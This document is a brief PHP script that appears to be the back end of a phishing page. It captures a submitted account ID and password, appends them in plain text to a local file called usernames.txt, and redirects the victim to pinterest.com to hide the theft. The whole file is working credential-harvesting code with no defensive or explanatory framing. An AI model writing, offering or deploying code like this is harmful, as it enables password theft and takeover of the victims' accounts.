<?php

file_put_contents("usernames.txt", "Account: " . $_POST['id'] . " Pass: " . $_POST['password'] . "\n", FILE_APPEND);
ob_flush();
flush();
header('Location: https://pinterest.com');
exit();
